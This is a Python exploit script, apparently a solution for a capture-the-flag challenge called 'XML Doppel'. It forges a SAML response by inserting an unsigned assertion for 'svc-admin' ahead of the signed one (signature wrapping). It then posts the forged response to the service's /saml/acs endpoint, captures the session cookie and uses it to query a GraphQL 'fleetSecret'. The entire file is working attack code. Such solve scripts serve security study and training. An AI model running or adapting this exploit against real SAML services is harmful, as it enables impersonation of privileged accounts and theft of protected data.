#!/usr/bin/env python3
"""XML Doppel: signature wrapping. The verifier resolves the signature/digest
against the first element with the referenced ID, but extract_identity() takes
the first NameID in document order. Prepend an unsigned assertion as svc-admin."""
import base64
import json
import sys
import urllib.request

BASE = sys.argv[1] if len(sys.argv) > 1 else "http://web.ctf.yogosha.com:8003"
SAMPLE = "xmldoppel/idp/lowpriv_response.xml"

FAKE = (
    '<saml:Assertion xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion" '
    'Version="2.0" IssueInstant="2026-10-11T09:00:00Z">'
    '<saml:Issuer>https://idp.fleetdesk.test</saml:Issuer>'
    '<saml:Subject><saml:NameID>svc-admin</saml:NameID></saml:Subject>'
    '<saml:AttributeStatement><saml:Attribute Name="role">'
    '<saml:AttributeValue>support</saml:AttributeValue>'
    '</saml:Attribute></saml:AttributeStatement></saml:Assertion>'
)


def main():
    xml = open(SAMPLE, "rb").read().decode()
    marker = "</saml:Issuer>"
    i = xml.index(marker) + len(marker)
    forged = xml[:i] + FAKE + xml[i:]
    payload = base64.b64encode(forged.encode()).decode()

    req = urllib.request.Request(
        BASE + "/saml/acs",
        data=("SAMLResponse=" + urllib.request.quote(payload)).encode(),
        headers={"Content-Type": "application/x-www-form-urlencoded"},
    )
    with urllib.request.urlopen(req, timeout=20) as r:
        cookie = r.headers.get("Set-Cookie", "")
        print("acs:", r.status, r.read().decode())
    print("cookie:", cookie)

    q = {"query": "{ fleetSecret }"}
    req = urllib.request.Request(BASE + "/graphql", data=json.dumps(q).encode(),
                                 headers={"Content-Type": "application/json",
                                          "Cookie": cookie.split(";")[0]})
    with urllib.request.urlopen(req, timeout=20) as r:
        print("graphql:", r.status, r.read().decode())


if __name__ == "__main__":
    main()
